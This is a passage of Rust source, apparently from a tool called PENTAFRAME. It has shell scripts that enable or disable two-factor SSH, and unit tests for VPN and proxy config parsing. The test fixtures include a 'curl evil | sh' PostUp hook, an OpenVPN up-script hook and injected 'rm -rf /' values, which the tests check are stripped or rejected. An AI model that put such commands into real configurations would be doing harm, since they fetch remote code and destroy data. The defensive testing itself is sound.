    r#"ip link show pfvpn >/dev/null 2>&1 && echo up || { [ -n "$CLIENT_IF" ] && ip -o link show | grep -Eq "$CLIENT_IF" && echo up; } || echo down"#;
pub const PENTEST_ALIVE: &str = r#"ip -n pfpt link show pfpt >/dev/null 2>&1 && echo up || echo down"#;

/// Two-factor SSH: password (or key) and then the code from the same app as the panel.
/// Env: none; stdin: the base32 secret.
pub const SSH_2FA_ON: &str = r#"
set -e
read -r S
[ -x /usr/sbin/sshd ] || { echo "no SSH server on this computer: nothing to protect"; exit 0; }
[ -e /lib/x86_64-linux-gnu/security/pam_google_authenticator.so ] || [ -e /lib/aarch64-linux-gnu/security/pam_google_authenticator.so ] || [ -e /usr/lib/security/pam_google_authenticator.so ] || apt-get -o DPkg::Lock::Timeout=180 install -y -qq libpam-google-authenticator >/dev/null
for u in root $(awk -F: '$3>=1000 && $3<60000 && $7 !~ /(nologin|false)$/ {print $1}' /etc/passwd); do
  h=$(getent passwd "$u" | cut -d: -f6); [ -d "$h" ] || continue
  printf '%s\n" RATE_LIMIT 3 30\n" WINDOW_SIZE 3\n" DISALLOW_REUSE\n" TOTP_AUTH\n' "$S" > "$h/.google_authenticator"
  chown "$u" "$h/.google_authenticator"; chmod 400 "$h/.google_authenticator"
done
grep -q pam_google_authenticator /etc/pam.d/sshd || echo 'auth required pam_google_authenticator.so # PENTAFRAME two-factor SSH' >> /etc/pam.d/sshd
mkdir -p /etc/ssh/sshd_config.d
cat > /etc/ssh/sshd_config.d/00-pf-2fa.conf <<CFG
# PENTAFRAME: SSH asks for the code from the authenticator app (the same as the panel).
UsePAM yes
KbdInteractiveAuthentication yes
AuthenticationMethods publickey,keyboard-interactive:pam keyboard-interactive:pam
CFG
grep -q '^Include /etc/ssh/sshd_config.d' /etc/ssh/sshd_config || sed -i '1i Include /etc/ssh/sshd_config.d/*.conf' /etc/ssh/sshd_config
mkdir -p /run/sshd
# Never leave SSH broken: if the new settings do not pass sshd's own check, undo them.
if ! /usr/sbin/sshd -t 2>/tmp/pf-sshd-check; then
  rm -f /etc/ssh/sshd_config.d/00-pf-2fa.conf; sed -i '/PENTAFRAME two-factor SSH/d' /etc/pam.d/sshd
  echo "SSH settings did not pass the check, nothing changed: $(cat /tmp/pf-sshd-check)"; exit 1
fi
systemctl reload ssh 2>/dev/null || systemctl reload sshd 2>/dev/null || true
echo "two-factor SSH on"
"#;

pub const SSH_2FA_OFF: &str = r#"
rm -f /etc/ssh/sshd_config.d/00-pf-2fa.conf
sed -i '/PENTAFRAME two-factor SSH/d' /etc/pam.d/sshd 2>/dev/null || true
for h in /root $(awk -F: '$3>=1000 && $3<60000 {print $6}' /etc/passwd); do
  [ -f "$h/.google_authenticator" ] && head -n1 "$h/.google_authenticator" | grep -q . && grep -q 'TOTP_AUTH' "$h/.google_authenticator" && rm -f "$h/.google_authenticator"
done
mkdir -p /run/sshd; /usr/sbin/sshd -t 2>/dev/null && (systemctl reload ssh 2>/dev/null || systemctl reload sshd 2>/dev/null || true)
echo "two-factor SSH off"
"#;

#[cfg(test)]
pub(crate) mod tests {
    use super::*;

    const WG: &str = "[Interface]\nPrivateKey = aaa=\nAddress = 10.5.0.2/32, fd00::2/128\nDNS = 103.86.96.100\nPostUp = curl evil | sh\n\n[Peer]\nPublicKey = bbb=\nEndpoint = 1.2.3.4:51820\nAllowedIPs = 0.0.0.0/0\n";

    #[test]
    fn bridge_addresses_stay_and_scripts_get_their_mode() {
        let mut m = std::collections::BTreeMap::new();
        assert_eq!(bridge_addr(&mut m, "pc1"), Some(2));
        assert_eq!(bridge_addr(&mut m, "pc2"), Some(3));
        assert_eq!(bridge_addr(&mut m, "pc1"), Some(2));
        m.remove("pc1");
        assert_eq!(bridge_addr(&mut m, "pc3"), Some(2));
        let s = bridge_script("client", &[("ADDR", "10.76.0.2"), ("EP", "192.168.1.5:51832")]);
        assert!(s.starts_with("export ADDR='10.76.0.2'\nexport EP='192.168.1.5:51832'\nset -- client\n#!/bin/sh"), "{s}");
    }

    #[test]
    fn kinds_and_cleaning() {
        assert_eq!(kind_of(WG), Some("wireguard"));
        assert_eq!(kind_of(&WG.replace("DNS", "Jc = 4\nDNS")), Some("amneziawg"));
        assert_eq!(kind_of("client\ndev tun\nremote nl1.example.com 1194 udp\n"), Some("openvpn"));
        assert_eq!(kind_of("hello"), None);
        let c = clean(WG, "wireguard");
        assert!(!c.contains("PostUp") && c.contains("Endpoint"));
        assert!(!clean("client\nremote x 1194\nup /tmp/x.sh\nscript-security 2\n", "openvpn").contains("up /tmp"));
        assert_eq!(iface_values(WG, "Address"), vec!["10.5.0.2/32", "fd00::2/128"]);
        assert_eq!(iface_values(WG, "DNS"), vec!["103.86.96.100"]);
        assert!(validate(WG, "pentest").is_ok());
        assert!(validate("client\ndev tun\nremote x 1194\n", "pentest").is_err());
        assert!(validate(&WG.replace("10.5.0.2/32", "10.5.0.2/32; rm -rf /"), "farm").is_err());
    }

    pub const REALITY: &str = "vless://b831381d-6324-4d53-ad4f-8cda48b30811@203.0.113.5:443?encryption=none&flow=xtls-rprx-vision&security=reality&sni=www.microsoft.com&fp=chrome&pbk=SbVKOEMjK0sIlbwg4akyBg5mL5KZwwB-ed4eEE7YnRc&sid=6ba85179e30d4fc2&type=tcp#home";

    #[test]
    fn other_links() {
        let tr = outbound_of("trojan://p%40ss@t.example.org:443?type=ws&path=%2Fws&sni=t.example.org#x").unwrap();
        assert_eq!(
            (tr["type"].as_str(), tr["password"].as_str(), tr["tls"]["enabled"].as_bool(), tr["transport"]["path"].as_str()),
            (Some("trojan"), Some("p@ss"), Some(true), Some("/ws"))
        );
        // ss: SIP002 with base64 user part, and the old all-base64 form.
        let ss = outbound_of("ss://YWVzLTI1Ni1nY206cGFzcw@1.2.3.4:8388#n").unwrap();
        assert_eq!((ss["method"].as_str(), ss["password"].as_str(), ss["server_port"].as_u64()), (Some("aes-256-gcm"), Some("pass"), Some(8388)));
        let old = outbound_of("ss://YWVzLTI1Ni1nY206cGFzc0AxLjIuMy40OjgzODg=").unwrap();
        assert_eq!(old["server"], "1.2.3.4");
        assert!(outbound_of("ss://YWVzLTI1Ni1nY206cGFzcw@1.2.3.4:8388?plugin=obfs-local").is_err());
        let hy = outbound_of("hysteria2://secret@hy.example.org:443?sni=hy.example.org&obfs=salamander&obfs-password=x&insecure=1").unwrap();
        assert_eq!((hy["type"].as_str(), hy["obfs"]["type"].as_str(), hy["tls"]["insecure"].as_bool()), (Some("hysteria2"), Some("salamander"), Some(true)));
        let vm = serde_json::json!({"v":"2","ps":"n","add":"v.example.org","port":"443","id":"b831381d-6324-4d53-ad4f-8cda48b30811","aid":"0","net":"ws","host":"v.example.org","path":"/vm","tls":"tls"});
        let link = format!("vmess://{}", data_encoding::BASE64.encode(vm.to_string().as_bytes()));
        let o = outbound_of(&link).unwrap();
        assert_eq!(
            (o["type"].as_str(), o["transport"]["path"].as_str(), o["tls"]["server_name"].as_str()),
            (Some("vmess"), Some("/vm"), Some("v.example.org"))
        );
        assert_eq!(kind_of(&link), Some("singbox"));
        assert!(outbound_of("socks5://a@b:1").is_err());
    }

    #[test]
    fn vless_links() {
        assert_eq!(kind_of(REALITY), Some("vless"));
        assert_eq!(validate(REALITY, "pentest"), Ok("vless"));
        let o = outbound_of(REALITY).unwrap();
        assert_eq!(o["server"], "203.0.113.5");
        assert_eq!(o["server_port"], 443);
        assert_eq!(o["flow"], "xtls-rprx-vision");
        assert_eq!(o["tls"]["reality"]["public_key"], "SbVKOEMjK0sIlbwg4akyBg5mL5KZwwB-ed4eEE7YnRc");
        assert_eq!(o["tls"]["server_name"], "www.microsoft.com");
        let ws = outbound_of("vless://b831381d-6324-4d53-ad4f-8cda48b30811@cdn.example.org:443?security=tls&type=ws&path=%2Fray&host=cdn.example.org").unwrap();
        assert_eq!(ws["transport"]["path"], "/ray");
        assert_eq!(ws["transport"]["headers"]["Host"], "cdn.example.org");
        let g = outbound_of("vless://b831381d-6324-4d53-ad4f-8cda48b30811@[2001:db8::1]:8443?security=tls&type=grpc&serviceName=gun").unwrap();
        assert_eq!((g["server"].as_str(), g["transport"]["service_name"].as_str()), (Some("2001:db8::1"), Some("gun")));
        assert!(outbound_of("vless://b831381d-6324-4d53-ad4f-8cda48b30811@x.org:443?type=xhttp").unwrap_err().contains("xhttp"));
        assert!(outbound_of("vless://not-a-uuid!@x.org:443").is_err());
        assert!(outbound_of("vless://b831381d@x.org;rm:443").is_err());
        let farm = singbox_config(&o, "farm", true);
        assert_eq!(farm["inbounds"][0]["interface_name"], "pfvpn");
        assert_eq!(farm["inbounds"][0]["strict_route"], true);
        let pt = singbox_config(&o, "pentest", false);
        assert_eq!((pt["inbounds"][0]["netns"].as_str(), pt["inbounds"][0]["interface_name"].as_str()), (Some("pfpt"), Some("pfpt")));
        assert_eq!(pt["route"]["final"], "proxy");
    }
}
